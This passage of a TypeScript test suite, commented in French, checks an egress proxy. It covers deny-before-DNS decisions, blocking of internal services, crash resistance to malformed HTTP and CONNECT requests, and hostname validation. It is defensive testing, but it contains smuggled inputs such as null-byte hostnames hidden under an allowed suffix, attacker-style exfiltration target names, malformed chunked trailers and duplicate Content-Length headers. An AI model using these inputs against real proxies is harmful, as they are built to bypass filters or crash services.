      SORTIE_HOTES: "dehors.test 127.0.0.0/8",
      SEARXNG_URL: "http://searxng.test:8080",
    });
    for (const cible of ["searxng.test:8080", "www.searxng.test:8080"]) {
      const refus = await connectThrough(sortie, cible);
      expect({ cible, refus: refus.split("\r\n")[0] }).toEqual({
        cible,
        refus: "HTTP/1.1 403 Forbidden",
      });
      expect(refus).toContain("one of this deployment's own services");
    }
    expect(demandes).toEqual([]);
  });

  test("chaîné au proxy de l'administration, un nom refusé ne part pas non plus au DNS ; un nom admis y part par son nom, comme avant", async () => {
    const amont = await amontFactice();
    const demandes = resolveurNote({});
    // SEARXNG_URL fait résoudre le nom visé, même derrière un proxy amont, pour le comparer au service.
    const sortie = await mandataire({
      SORTIE_HOTES: "dehors.test",
      EGRESS_PROXY_DEFAULT: amont.url,
      SEARXNG_URL: "http://searxng.test:8080",
    });
    expect(
      await connectThrough(sortie, "secret-donnee.attaquant.test:443"),
    ).toStartWith("HTTP/1.1 403");
    expect(
      await enClair(sortie, "http://secret-donnee.attaquant.test/"),
    ).toStartWith("HTTP/1.1 403");
    expect(demandes).toEqual([]);
    expect(await connectThrough(sortie, "dehors.test:443")).toStartWith(
      "HTTP/1.1 200",
    );
    expect(amont.tunnels).toEqual(["dehors.test:443"]);
    expect([...demandes].sort()).toEqual(["dehors.test", "searxng.test"]);
  });

  test("un filtre qui juge les noms d'abord refuse sans résolution dès qu'une des politiques refuse", async () => {
    const filter = await startEgressFilter({
      env: {},
      judgeNamesBeforeResolving: true,
    });
    const demandes = resolveurNote({ "site.test": ["10.0.0.5"] });
    // Sans identifiants, la connexion est jugée par toutes les politiques du poste.
    setEgressPolicy("veille", {
      mode: "allowlist_only",
      rules: [{ type: "domain", value: "site.test" }],
    });
    setEgressPolicy("redaction", { mode: "allowlist_only", rules: [] });
    expect(await connectThrough(filter.port, "site.test:443")).toStartWith(
      "HTTP/1.1 403",
    );
    expect(demandes).toEqual([]);
  });
});

/**
 * Escouade (#982) : `decide` est partagé avec le filtre du poste. Le jugement d'avant la résolution
 * n'y vaut que pour le mandataire (`judgeNamesBeforeResolving`) : le poste, en direct ou derrière un
 * proxy amont, résout comme avant. Hors de la composition, son terminal joint le DNS sans le filtre ;
 * dedans, il ne résout que par le mandataire (plus haut, « le filtre du poste résout par le
 * mandataire »).
 */
describe("hors du mandataire, le filtre du poste résout comme avant #982", () => {
  test("en direct, un nom est résolu avant d'être jugé, refusé ou non", async () => {
    const filter = await startEgressFilter({ env: {} });
    const demandes = resolveurNote({ "ailleurs.test": ["10.0.0.5"] });
    setEgressPolicy("veille", {
      mode: "allowlist_only",
      rules: [{ type: "domain", value: "dehors.test" }],
    });
    expect(
      await connectThrough(filter.port, "ailleurs.test:443", "veille"),
    ).toStartWith("HTTP/1.1 403");
    expect(demandes).toEqual(["ailleurs.test"]);
  });

  test("derrière un proxy amont, un nom n'est résolu que si une règle de plage le demande", async () => {
    const amont = await amontFactice();
    const filter = await startEgressFilter({
      env: { EGRESS_PROXY_DEFAULT: amont.url },
    });
    const demandes = resolveurNote({ "ailleurs.test": ["192.0.2.7"] });
    setEgressPolicy("veille", {
      mode: "allowlist_only",
      rules: [{ type: "domain", value: "dehors.test" }],
    });
    expect(
      await connectThrough(filter.port, "ailleurs.test:443", "veille"),
    ).toStartWith("HTTP/1.1 403");
    expect(demandes).toEqual([]);
    setEgressPolicy("veille", {
      mode: "allowlist_only",
      rules: [
        { type: "domain", value: "dehors.test" },
        { type: "cidr", value: "10.0.0.0/8" },
      ],
    });
    expect(
      await connectThrough(filter.port, "ailleurs.test:443", "veille"),
    ).toStartWith("HTTP/1.1 403");
    expect(demandes).toEqual(["ailleurs.test"]);
    expect(amont.tunnels).toEqual([]);
  });
});

describe("refusalBeforeResolution : la règle de la décision, jugée sans adresse (#982)", () => {
  test("un nom que rien ne peut admettre est refusé ; un nom qu'une adresse peut encore admettre ne l'est pas", () => {
    const { policy } = admis("site.fr:443 *.gouv.fr 10.0.0.5:8000");
    expect(
      refusalBeforeResolution(policy, "secret.attaquant.test", 443),
    ).toEqual({
      allowed: false,
      reason:
        "secret.attaquant.test:443 is not on this deployment's network allowlist.",
    });
    expect(refusalBeforeResolution(policy, "Site.FR.", 443)).toBeNull();
    expect(refusalBeforeResolution(policy, "site.fr", 22)).not.toBeNull();
    expect(refusalBeforeResolution(policy, "albert.gouv.fr", 443)).toBeNull();
    // 10.0.0.5:8000 admettrait un nom qui s'y résout, sur ce port.
    expect(
      refusalBeforeResolution(policy, "secret.attaquant.test", 8000),
    ).toBeNull();
    // Une adresse n'a rien à résoudre.
    expect(refusalBeforeResolution(policy, "10.0.0.6", 443)).toBeNull();
    expect(refusalBeforeResolution(policy, "[2001:db8::1]", 443)).toBeNull();
    // Sous `deny_all`, une plage ne rouvre rien ; sous `allow_all`, tout nom peut passer.
    const plage: EgressRule = { type: "cidr", value: "0.0.0.0/0" };
    expect(
      refusalBeforeResolution(
        { mode: "deny_all", rules: [plage] },
        "site.fr",
        443,
      )?.allowed,
    ).toBe(false);
    expect(
      refusalBeforeResolution({ mode: "allow_all", rules: [] }, "site.fr", 443),
    ).toBeNull();
    // Un service refusé l'est par son nom, même sous une plage qui couvre le port.
    const service: EgressPolicy = {
      mode: "allowlist_only",
      rules: [plage],
      refusedServices: ["searxng.test"],
    };
    for (const nom of ["searxng.test", "www.searxng.test"])
      expect(refusalBeforeResolution(service, nom, 8080)?.reason).toBe(
        `${nom} is one of this deployment's own services, which no Bot may reach. Bots search with their search tool.`,
      );
    // Le refus est dit à qui il s'adresse, comme celui de la décision.
    expect(
      refusalBeforeResolution(policy, "ailleurs.test", 443, "person")?.reason,
    ).toBe("This browser may not open ailleurs.test:443.");
  });

  test("elle ne refuse jamais ce que la décision admettrait, quelles que soient les adresses du nom", () => {
    const politiques: EgressPolicy[] = [
      admis("site.fr:443 *.gouv.fr 10.0.0.5:8000").policy,
      admis("site.fr 127.0.0.1").policy,
      admis("*").policy,
      admis("").policy,
      {
        mode: "defaults_plus_allowlist",
        rules: [{ type: "cidr", value: "172.18.0.0/16", ports: "8080" }],
      },
      { mode: "deny_all", rules: [{ type: "cidr", value: "0.0.0.0/0" }] },
      { mode: "allow_all", rules: [], refusedServices: ["searxng.test"] },
      {
        mode: "allowlist_only",
        rules: [
          { type: "domain", value: "searxng.test" },
          { type: "cidr", value: "0.0.0.0/0" },
        ],
        refusedServices: ["searxng.test", "172.18.0.9"],
      },
    ];
    const noms = [
      "site.fr",
      "x.site.fr",
      "albert.gouv.fr",
      "github.com",
      "secret.attaquant.test",
      "searxng.test",
      "www.searxng.test",
      "127.1",
      "localhost",
    ];
    const reponses = [
      [],
      ["93.184.215.14"],
      ["10.0.0.5"],
      ["127.0.0.1"],
      ["169.254.169.254"],
      ["10.0.0.5", "93.184.215.14"],
      ["172.18.0.9"],
      ["2001:4860:4860::8888"],
    ];
    let refus = 0;
    for (const policy of politiques)
      for (const nom of noms)
        for (const port of [22, 443, 8000, 8080]) {
          const avant = refusalBeforeResolution(policy, nom, port);
          if (!avant) continue;
          refus++;
          // Le même refus que la décision sans adresse.
          expect(avant).toEqual(egressDecision(policy, nom, port));
          for (const resolu of reponses)
            for (const services of [[], ["172.18.0.9"]])
              expect({
                policy,
                nom,
                port,
                resolu,
                admis: egressDecision(
                  policy,
                  nom,
                  port,
                  resolu,
                  "bot",
                  services,
                ).allowed,
              }).toEqual({ policy, nom, port, resolu, admis: false });
        }
    // Pas une preuve vide : bien des noms sont refusés avant toute résolution.
    expect(refus).toBeGreaterThan(100);
  });
});

/**
 * Escouade (#1000) : une requête brute au port `port` de la boucle locale, et la première ligne de ce
 * qui revient, ou "" quand la connexion se ferme sans réponse. `couperApresMs` : le client coupe la
 * connexion au milieu de sa requête.
 */
function premiereLigne(
  port: number,
  requete: string | Buffer,
  couperApresMs?: number,
): Promise<string> {
  return new Promise((resolve) => {
    const socket = connect(port, "127.0.0.1", () => {
      socket.write(requete);
      if (couperApresMs !== undefined)
        setTimeout(() => socket.destroy(), couperApresMs);
    });
    let vu = "";
    socket.setTimeout(5_000, () => socket.destroy());
    socket.on("data", (chunk) => {
      vu += chunk.toString("latin1");
      if (vu.includes("\r\n")) socket.destroy();
    });
    socket.on("error", () => undefined);
    socket.on("close", () => resolve(vu.split("\r\n")[0] ?? ""));
  });
}

/** Escouade (#1000) : tout ce qui revient d'une requête brute, jusqu'à ce que la connexion se ferme. */
function reponseEntiere(port: number, requete: string): Promise<string> {
  return new Promise((resolve) => {
    const socket = connect(port, "127.0.0.1", () => socket.write(requete));
    let vu = "";
    socket.setTimeout(5_000, () => socket.destroy());
    socket.on("data", (chunk) => {
      vu += chunk.toString("latin1");
    });
    socket.on("error", () => undefined);
    socket.on("close", () => resolve(vu));
  });
}

/** Un corps découpé dont le trailer est mal formé : un nom à l'espace, ou une valeur à l'octet 01. */
const TRAILER_NOM = "2\r\nok\r\n0\r\nx t: 1\r\n\r\n";
const TRAILER_VALEUR = "2\r\nok\r\n0\r\nx-t: \x01\r\n\r\n";
const DECOUPE = "HTTP/1.1 200 OK\r\ntransfer-encoding: chunked\r\n\r\n";

const SANTE =
  "GET /sante HTTP/1.1\r\nHost: sortie\r\nConnection: close\r\n\r\n";
const LU_400 = "HTTP/1.1 400 Bad Request";
const LU_502 = "HTTP/1.1 502 Bad Gateway";
/** Une requête que l'analyseur HTTP de Bun refuse lui-même : un 4xx, ou la connexion fermée. */
const REFUSEE_PAR_L_ANALYSEUR = /^(HTTP\/1\.1 4\d\d .*)?$/;

/**
 * Escouade (#1000) : le mandataire dans un processus à lui (`tests/fixtures/sortie-sans-dns.ts`),
 * démarré comme `bun src/sortie.ts` le démarre, sans DNS. Une erreur que rien ne rattrape l'arrête : un
 * test le voit à `sorti()`, et à `/sante` qui ne répond plus.
 */
async function sortieEnProcessus(env: Record<string, string>) {
  const enfant = Bun.spawn(
    [process.execPath, "tests/fixtures/sortie-sans-dns.ts"],
    {
      cwd: join(import.meta.dir, ".."),
      env: { ...process.env, SORTIE_ECOUTE: "127.0.0.1", ...env },
      stdout: "pipe",
      stderr: "pipe",
    },
  );
  let ecrit = "";
  let annoncer: (port: number) => void = () => undefined;
  const pret = new Promise<number>((resolve) => {
    annoncer = resolve;
  });
  const lire = async (flux: ReadableStream<Uint8Array>) => {
    const decodeur = new TextDecoder();
    for await (const morceau of flux) {
      ecrit += decodeur.decode(morceau, { stream: true });
      const lu = /à l'écoute sur le port (\d+)/.exec(ecrit);
      if (lu) annoncer(Number(lu[1]));
    }
  };
  const lus = Promise.all([lire(enfant.stdout), lire(enfant.stderr)]);
  const port = await Promise.race([
    pret,
    enfant.exited.then(async (code) => {
      await lus;
      throw new Error(`sortie n'a pas démarré (${code}) : ${ecrit}`);
    }),
  ]);
  return {
    port,
    pid: enfant.pid,
    /** Les noms qu'il a demandés au résolveur, au filtre comme à `/resoudre`. */
    resolus: () =>
      [...ecrit.matchAll(/^RESOLUTION (.+)$/gm)].map(
        (lu) => JSON.parse(lu[1] ?? '""') as string,
      ),
    /** Son code de sortie, ou null tant qu'il tourne. */
    sorti: () => enfant.exitCode,
    arreter: async () => {
      enfant.kill();
      await enfant.exited;
    },
  };
}

/**
 * Un site sur la boucle locale, qui répond selon le chemin demandé : `/zero`, un statut `000` que
 * l'analyseur lit et que `writeHead` refuse ; `/coupe`, une réponse remise à zéro au milieu de son
 * corps ; `/trailer-nom` et `/trailer-valeur`, un corps découpé au trailer mal formé ; tout autre
 * chemin, la connexion fermée sans réponse.
 */
async function siteDefaillant(): Promise<number> {
  const server = createServer((socket) => {
    socket.on("error", () => undefined);
    socket.once("data", (chunk) => {
      const ligne = chunk.toString("latin1").split("\r\n")[0] ?? "";
      if (ligne.includes(" /zero ")) {
        socket.end("HTTP/1.1 000 Zero\r\ncontent-length: 0\r\n\r\n");
      } else if (ligne.includes(" /trailer-nom ")) {
        socket.end(DECOUPE + TRAILER_NOM);
      } else if (ligne.includes(" /trailer-valeur ")) {
        socket.end(DECOUPE + TRAILER_VALEUR);
      } else if (ligne.includes(" /trailer-valide ")) {
        socket.end(`${DECOUPE}2\r\nok\r\n0\r\nx-t: 1\r\n\r\n`);
      } else if (ligne.includes(" /coupe ")) {
        socket.write("HTTP/1.1 200 OK\r\ncontent-length: 100\r\n\r\nabc");
        setTimeout(() => socket.resetAndDestroy(), 50);
      } else {
        socket.end();
      }
    });
  });
  servers.push(server as unknown as Server);
  await new Promise<void>((done) => server.listen(0, "127.0.0.1", done));
  return (server.address() as { port: number }).port;
}

/**
 * Un proxy de l'administration défaillant (`EGRESS_PROXY_DEFAULT`), selon l'hôte visé : `remise.`, une
 * remise à zéro ; `illisible.`, une réponse qui n'est pas du HTTP ; `muet.`, la connexion fermée sans
 * réponse ; `trailer.`, un corps découpé au trailer mal formé ; tout autre, un statut `000`.
 */
async function amontDefaillant(): Promise<string> {
  const server = createServer((socket) => {
    socket.on("error", () => undefined);
    socket.once("data", (chunk) => {
      const ligne = chunk.toString("latin1").split("\r\n")[0] ?? "";
      if (ligne.includes("remise.")) socket.resetAndDestroy();
      else if (ligne.includes("trailer.")) socket.end(DECOUPE + TRAILER_NOM);
      else if (ligne.includes("illisible.")) socket.end("BONJOUR\r\n\r\n");
      else if (ligne.includes("muet.")) socket.end();
      else socket.end("HTTP/1.1 000 Zero\r\ncontent-length: 0\r\n\r\n");
    });
  });
  servers.push(server as unknown as Server);
  await new Promise<void>((done) => server.listen(0, "127.0.0.1", done));
  return `http://127.0.0.1:${(server.address() as { port: number }).port}`;
}

/** Un nom de 253 octets, le plus long qu'un nom d'hôte puisse être, sous `admis.exemple.fr`. */
const NOM_253 = `${"a".repeat(63)}.${"b".repeat(63)}.${"c".repeat(63)}.${"d".repeat(44)}.admis.exemple.fr`;
/** Un octet de trop. */
const NOM_254 = `${"a".repeat(63)}.${"b".repeat(63)}.${"c".repeat(63)}.${"d".repeat(45)}.admis.exemple.fr`;
const ETIQUETTE_63 = `${"a".repeat(63)}.admis.exemple.fr`;
const ETIQUETTE_64 = `${"a".repeat(64)}.admis.exemple.fr`;

/**
 * Escouade (#1000) : aucune requête ne fait tomber `sortie`. Une seule requête à l'URL invalide
 * (`GET http://a%00b.exemple.fr/`) l'arrêtait : l'erreur de `new URL` dans `routesDeSortie` n'était
 * rattrapée par rien. Un statut `000` d'un site admis l'arrêtait de même, dans le rappel de
 * `forwardPlain`. Le terminal de n'importe quel ordinateur coupait ainsi la sortie de tous.
 */
describe("aucune requête ne fait tomber sortie (#1000)", () => {
  test("chaque requête illisible reçoit un 400 ou est fermée, sortie répond encore après chacune, et aucune n'est résolue", async () => {
    const site = await siteDefaillant();
    const sortie = await sortieEnProcessus({
      SORTIE_HOTES: `admis.exemple.fr 127.0.0.1:${site}`,
    });
    const geant = "x".repeat(100_000);
    const cas: [
      nom: string,
      requete: string | Buffer,
      attendu: string | RegExp,
      couperApresMs?: number,
    ][] = [
      // La cible d'une requête en clair, que `URL` ne lit pas.
      [
        "URL à l'octet nul",
        "GET http://a%00b.exemple.fr/ HTTP/1.1\r\nHost: x\r\n\r\n",
        LU_400,
      ],
      [
        "URL au port hors limites",
        "GET http://admis.exemple.fr:99999/ HTTP/1.1\r\nHost: x\r\n\r\n",
        LU_400,
      ],
      [
        "chemin à l'hôte illisible",
        "GET //a%00b/ HTTP/1.1\r\nHost: x\r\n\r\n",
        LU_400,
      ],
      [
        "URL au crochet ouvert",
        "GET http://[/ HTTP/1.1\r\nHost: x\r\n\r\n",
        LU_400,
      ],
      // Un hôte que `URL` lit, mais qui n'est pas un nom, ou le port 0.
      [
        "HTTP, étiquette vide",
        "GET http://a..admis.exemple.fr/ HTTP/1.1\r\nHost: x\r\n\r\n",
        LU_400,
      ],
      [
        "HTTP, étiquette de 64 octets",
        `GET http://${ETIQUETTE_64}/ HTTP/1.1\r\nHost: x\r\n\r\n`,
        LU_400,
      ],
      [
        "HTTP, port 0",
        "GET http://admis.exemple.fr:0/ HTTP/1.1\r\nHost: x\r\n\r\n",
        LU_400,
      ],
      // Une cible CONNECT illisible.
      ["CONNECT sans hôte", "CONNECT :443 HTTP/1.1\r\n\r\n", LU_400],
      [
        "CONNECT au port vide",
        "CONNECT admis.exemple.fr: HTTP/1.1\r\n\r\n",
        LU_400,
      ],
      [
        "CONNECT au port 0",
        "CONNECT admis.exemple.fr:0 HTTP/1.1\r\n\r\n",
        LU_400,
      ],
      [
        "CONNECT au port 65536",
        "CONNECT admis.exemple.fr:65536 HTTP/1.1\r\n\r\n",
        LU_400,
      ],
      [
        "CONNECT au port 0x1bb",
        "CONNECT admis.exemple.fr:0x1bb HTTP/1.1\r\n\r\n",
        LU_400,
      ],
      [
        "CONNECT au port +443",
        "CONNECT admis.exemple.fr:+443 HTTP/1.1\r\n\r\n",
        LU_400,
      ],
      [
        "CONNECT d'un nom entre crochets",
        "CONNECT [admis.exemple.fr]:443 HTTP/1.1\r\n\r\n",
        LU_400,
      ],
      [
        "CONNECT au crochet ouvert",
        "CONNECT [::1:443 HTTP/1.1\r\n\r\n",
        LU_400,
      ],
      [
        "CONNECT d'une IPv6 sans crochets",
        "CONNECT ::1:443 HTTP/1.1\r\n\r\n",
        LU_400,
      ],
      [
        "CONNECT d'un %00 sous un suffixe admis",
        "CONNECT x.attaquant.test%00.admis.exemple.fr:443 HTTP/1.1\r\n\r\n",
        LU_400,
      ],
      [
        "CONNECT, étiquette vide",
        "CONNECT a..admis.exemple.fr:443 HTTP/1.1\r\n\r\n",
        LU_400,
      ],
      [
        "CONNECT, étiquette de 64 octets",
        `CONNECT ${ETIQUETTE_64}:443 HTTP/1.1\r\n\r\n`,
        LU_400,
      ],
      // `/resoudre` d'un nom mal écrit, sous un suffixe admis.
      [
        "/resoudre d'un octet nul",
        "GET /resoudre?nom=x.attaquant.test%00.admis.exemple.fr HTTP/1.1\r\nHost: x\r\n\r\n",
        LU_400,
      ],
      [
        "/resoudre d'un caractère de contrôle",
        "GET /resoudre?nom=x%01.admis.exemple.fr HTTP/1.1\r\nHost: x\r\n\r\n",
        LU_400,
      ],
      [
        "/resoudre d'une espace",
        "GET /resoudre?nom=x%20.admis.exemple.fr HTTP/1.1\r\nHost: x\r\n\r\n",
        LU_400,
      ],
      [
        "/resoudre de deux points finaux",
        "GET /resoudre?nom=admis.exemple.fr.. HTTP/1.1\r\nHost: x\r\n\r\n",
        LU_400,
      ],
      // Ce que l'analyseur HTTP de Bun refuse avant le filtre.
      [
        "CONNECT à la cible vide",
        "CONNECT  HTTP/1.1\r\n\r\n",
        REFUSEE_PAR_L_ANALYSEUR,
      ],
      [
        "en-tête géant",
        `GET /sante HTTP/1.1\r\nHost: x\r\nX-Geant: ${geant}\r\n\r\n`,
        REFUSEE_PAR_L_ANALYSEUR,
      ],
      [
        "CONNECT d'une cible géante",
        `CONNECT ${geant}.admis.exemple.fr:443 HTTP/1.1\r\n\r\n`,
        REFUSEE_PAR_L_ANALYSEUR,
      ],
      [
        "méthode inconnue",
        "BREW http://admis.exemple.fr/ HTTP/1.1\r\nHost: x\r\n\r\n",
        REFUSEE_PAR_L_ANALYSEUR,
      ],
      ["ligne illisible", "BONJOUR\r\n\r\n", REFUSEE_PAR_L_ANALYSEUR],
      [
        "octets binaires",
        Buffer.from([0, 1, 2, 3, 13, 10, 13, 10]),
        REFUSEE_PAR_L_ANALYSEUR,
      ],
      [
        "deux Content-Length",
        "POST http://admis.exemple.fr/ HTTP/1.1\r\nHost: x\r\nContent-Length: 1\r\nContent-Length: 2\r\n\r\nab",
        REFUSEE_PAR_L_ANALYSEUR,
      ],
      [
        "en-tête au caractère de contrôle",
        "GET /sante HTTP/1.1\r\nHost: x\r\nX: a\x01b\r\n\r\n",
        REFUSEE_PAR_L_ANALYSEUR,
      ],
      // La connexion coupée par le client, au milieu de sa requête.
      [
        "CONNECT coupé au milieu de ses en-têtes",
        "CONNECT admis.exemple.fr:443 HTTP/1.1\r\nHo",
        "",
        50,
      ],
      [
        "requête en clair coupée au milieu de son corps",
        `POST http://127.0.0.1:${site}/ HTTP/1.1\r\nHost: x\r\nContent-Length: 100\r\n\r\nabc`,
        /^(HTTP\/1\.1 502 Bad Gateway)?$/,
        50,
      ],
      // Le site joint, admis par son adresse : une réponse que le mandataire ne sait pas réécrire, une
      // réponse coupée, ou aucune.
      [
        "un site qui répond un statut 000",
        `GET http://127.0.0.1:${site}/zero HTTP/1.1\r\nHost: x\r\n\r\n`,
        LU_502,
      ],
      [
        "un site qui coupe au milieu de sa réponse",
        `GET http://127.0.0.1:${site}/coupe HTTP/1.1\r\nHost: x\r\n\r\n`,
        "HTTP/1.1 200 OK",
      ],
      [
        "un site qui ferme sans répondre",
        `GET http://127.0.0.1:${site}/rien HTTP/1.1\r\nHost: x\r\n\r\n`,
        LU_502,
      ],
      // Le témoin : un nom admis et bien écrit est résolu, et la mesure le voit.
      [
        "/resoudre d'un nom admis",
        "GET /resoudre?nom=admis.exemple.fr HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n",
        "HTTP/1.1 200 OK",
      ],
    ];
    try {
      for (const [nom, requete, attendu, couperApresMs] of cas) {
        const reponse = await premiereLigne(
          sortie.port,
          requete,
          couperApresMs,
        );
        const sante = await premiereLigne(sortie.port, SANTE);
        const vu =
          typeof attendu === "string" || !attendu.test(reponse)
            ? reponse
            : attendu;
        expect({ nom, reponse: vu, sante, sorti: sortie.sorti() }).toEqual({
          nom,
          reponse: attendu,
          sante: "HTTP/1.1 200 OK",
          sorti: null,
        });
      }
      // Seul le témoin a été demandé au résolveur : aucun nom mal écrit, aucune cible illisible.
      expect(sortie.resolus()).toEqual(["admis.exemple.fr"]);
    } finally {
      await sortie.arreter();
    }
  }, 30_000);

  test("un proxy de l'administration qui remet à zéro, répond de travers, se tait ou répond un statut 000 : 502, et sortie répond encore", async () => {
    const amont = await amontDefaillant();
    const sortie = await sortieEnProcessus({
      SORTIE_HOTES: "admis.exemple.fr",
      EGRESS_PROXY_DEFAULT: amont,
    });
    const cas: [nom: string, requete: string][] = [
      [
        "CONNECT, remise à zéro",
        "CONNECT remise.admis.exemple.fr:443 HTTP/1.1\r\n\r\n",
      ],
      [
        "CONNECT, réponse illisible",
        "CONNECT illisible.admis.exemple.fr:443 HTTP/1.1\r\n\r\n",
      ],
      [
        "CONNECT, fermé sans réponse",
        "CONNECT muet.admis.exemple.fr:443 HTTP/1.1\r\n\r\n",
      ],
      [
        "en clair, statut 000",
        "GET http://zero.admis.exemple.fr/ HTTP/1.1\r\nHost: x\r\n\r\n",
      ],
      [
        "en clair, fermé sans réponse",
        "GET http://muet.admis.exemple.fr/ HTTP/1.1\r\nHost: x\r\n\r\n",
      ],
    ];
    try {
      for (const [nom, requete] of cas) {
        const reponse = await premiereLigne(sortie.port, requete);
        const sante = await premiereLigne(sortie.port, SANTE);
        expect({ nom, reponse, sante, sorti: sortie.sorti() }).toEqual({
          nom,
          reponse: LU_502,
          sante: "HTTP/1.1 200 OK",
          sorti: null,
        });
      }
      // Derrière le proxy de l'administration, c'est lui qui résout un nom admis.
      expect(sortie.resolus()).toEqual([]);
    } finally {
      await sortie.arreter();
    }
  }, 30_000);

  test("un corps découpé au trailer mal formé, d'un site ou du proxy de l'administration : la réponse est coupée, pas finie, et sortie répond encore", async () => {
    const site = await siteDefaillant();
    const amont = await amontDefaillant();
    const direct = await sortieEnProcessus({
      SORTIE_HOTES: `127.0.0.1:${site}`,
    });
    const derriere = await sortieEnProcessus({
      SORTIE_HOTES: "admis.exemple.fr",
      EGRESS_PROXY_DEFAULT: amont,
    });
    const enClair = (url: string) =>
      `GET ${url} HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n`;
    // `finie` : la réponse rendue au client se termine par le dernier morceau, `0\r\n\r\n`. Un client
    // la prend alors pour entière.
    const cas: [
      nom: string,
      sortie: typeof direct,
      requete: string,
      finie: boolean,
    ][] = [
      [
        "site, un nom de trailer à l'espace",
        direct,
        enClair(`http://127.0.0.1:${site}/trailer-nom`),
        false,
      ],
      [
        "site, une valeur de trailer à l'octet 01",
        direct,
        enClair(`http://127.0.0.1:${site}/trailer-valeur`),
        false,
      ],
      [
        "proxy de l'administration, un nom de trailer à l'espace",
        derriere,
        enClair("http://trailer.admis.exemple.fr/"),
        false,
      ],
      // Le témoin : un trailer bien formé, la réponse passe entière.
      [
        "site, un trailer bien formé",
        direct,
        enClair(`http://127.0.0.1:${site}/trailer-valide`),
        true,
      ],
    ];
    try {
      for (const [nom, sortie, requete, finie] of cas) {
        const debut = performance.now();
        const reponse = await reponseEntiere(sortie.port, requete);
        // Escouade (#1020) : coupée par le mandataire, pas par l'échéance de 5 s du client.
        const coupee = performance.now() - debut < 4_000;
        const sante = await premiereLigne(sortie.port, SANTE);
        expect({
          nom,
          finie: reponse.endsWith("\r\n0\r\n\r\n"),
          coupee,
          sante,
          sorti: sortie.sorti(),
        }).toEqual({
          nom,
          finie,
          coupee: true,
          sante: "HTTP/1.1 200 OK",
          sorti: null,
        });
      }
    } finally {
      await direct.arreter();
      await derriere.arreter();
    }
  }, 30_000);

  test("une cible que URL ne lit pas n'est pas une route : routesDeSortie rend la main au filtre, qui répond 400", async () => {
    const routes = routesDeSortie(admis("admis.exemple.fr"), {
      resoudre: async () => ["192.0.2.1"],
      journal: () => undefined,
    });
    for (const url of [
      "http://a%00b.exemple.fr/",
      "//a%00b/",
      "http://admis.exemple.fr:99999/",
    ])
      expect({ url, ...(await route(routes, url)) }).toEqual({
        url,
        answered: false,
        body: "",
      });
  });

  test("une erreur levée en jugeant une requête reçoit un 400, et le filtre sert la suivante", async () => {
    const port = await dehors();
    resolveurNote({});
    const filter = await startEgressFilter({
      env: {},
      onRefusal: () => {
        throw new Error("journal en panne");
      },
      ownRoutes: async () => {
        throw new Error("route en panne");
      },
    });
    setEgressPolicy("veille", {
      mode: "allowlist_only",
      rules: [{ type: "cidr", value: "127.0.0.1/32" }],
    });
    expect(
      await premiereLigne(
        filter.port,
        "CONNECT refuse.test:443 HTTP/1.1\r\n\r\n",
      ),
    ).toBe(LU_400);
    expect(
      await premiereLigne(
        filter.port,
        "GET http://refuse.test/ HTTP/1.1\r\nHost: refuse.test\r\n\r\n",
      ),
    ).toBe(LU_400);
    expect(
      await premiereLigne(
        filter.port,
        "GET /route HTTP/1.1\r\nHost: x\r\n\r\n",
      ),
    ).toBe(LU_400);
    expect(
      await premiereLigne(
        filter.port,
        `CONNECT 127.0.0.1:${port} HTTP/1.1\r\n\r\n`,
      ),
    ).toBe("HTTP/1.1 200 Connection Established");
  });
});

/**
 * Escouade (#1000) : un nom qui ne s'écrit pas comme un nom d'hôte n'est jamais résolu ni utilisé, sur
 * aucune voie du mandataire. `/resoudre?nom=x.attaquant.test%00.admis.exemple.fr` rendait 200, et le
 * résolveur recevait un nom à l'octet nul : un résolveur qui coupe le nom à cet octet aurait demandé
 * `x.attaquant.test` au DNS.
 */
describe("un nom mal écrit n'est ni résolu ni joint (#1000)", () => {
  test("isHostName : des étiquettes de 1 à 63 octets, de lettres, chiffres, tirets ou soulignés, 253 octets au plus", () => {
    for (const nom of [
      "admis.exemple.fr",
      "Admis.Exemple.FR.",
      "x_y.admis.exemple.fr",
      "searxng",
      "127.1",
      ETIQUETTE_63,
      NOM_253,
    ])
      expect({ nom, lu: isHostName(nom) }).toEqual({ nom, lu: true });
    for (const nom of [
      "",
      ".",
      "x.attaquant.test\0.admis.exemple.fr",
      "x\x01.admis.exemple.fr",
      "x\x7f.admis.exemple.fr",
      " admis.exemple.fr",
      "admis .exemple.fr",
      "admis.exemple.fr\t",
      ".admis.exemple.fr",
      "a..admis.exemple.fr",
      "admis.exemple.fr..",
      ETIQUETTE_64,
      NOM_254,
      "x%00.admis.exemple.fr",
      "x/y.admis.exemple.fr",
      "x@admis.exemple.fr",
      "K.admis.exemple.fr",
      "bücher.admis.exemple.fr",
      "::1",
      "[::1]",
    ])
      expect({ nom, lu: isHostName(nom) }).toEqual({ nom, lu: false });
  });

  test("/resoudre : un nom mal écrit rend 400 sans résolution, même sous un suffixe admis ; un nom bien écrit, jusqu'à 253 octets, est résolu", async () => {
    const demandes: string[] = [];
    const journal: string[] = [];
    const routes = routesDeSortie(admis("admis.exemple.fr"), {
      resoudre: async (nom) => {
        demandes.push(nom);
        return ["192.0.2.1"];
      },
      journal: (ligne) => journal.push(ligne),
    });
    for (const nom of [
      "x.attaquant.test%00.admis.exemple.fr",
      "x%01.admis.exemple.fr",
      "x%7F.admis.exemple.fr",
      "%20admis.exemple.fr",
      "x%20.admis.exemple.fr",
      "admis.exemple.fr%09",
      ".admis.exemple.fr",
      "a..admis.exemple.fr",
      "admis.exemple.fr..",
      ETIQUETTE_64,
      NOM_254,
      "x%2Fy.admis.exemple.fr",
      "x%25.admis.exemple.fr",
      "%E2%84%AA.admis.exemple.fr",
    ])
      expect({
        nom,
        status: (await route(routes, `/resoudre?nom=${nom}`)).status,
      }).toEqual({ nom, status: 400 });
    expect(demandes).toEqual([]);
    // Un nom mal écrit n'est pas écrit au journal non plus.
    expect(journal).toEqual([]);
    for (const nom of [
      "Admis.Exemple.FR.",
      "x_y.admis.exemple.fr",
      ETIQUETTE_63,
      NOM_253,
    ])
      expect({
        nom,
        status: (await route(routes, `/resoudre?nom=${nom}`)).status,
      }).toEqual({ nom, status: 200 });
    expect(demandes).toEqual([
      "admis.exemple.fr",
      "x_y.admis.exemple.fr",
      ETIQUETTE_63,
      NOM_253,
    ]);
  });

  test("CONNECT et HTTP en adresse absolue : une cible mal écrite rend 400, sans résolution ni journal ; un nom admis et bien écrit est résolu", async () => {
    const demandes = resolveurNote({ "x_y.admis.exemple.fr": ["10.0.0.9"] });
    const journal: string[] = [];
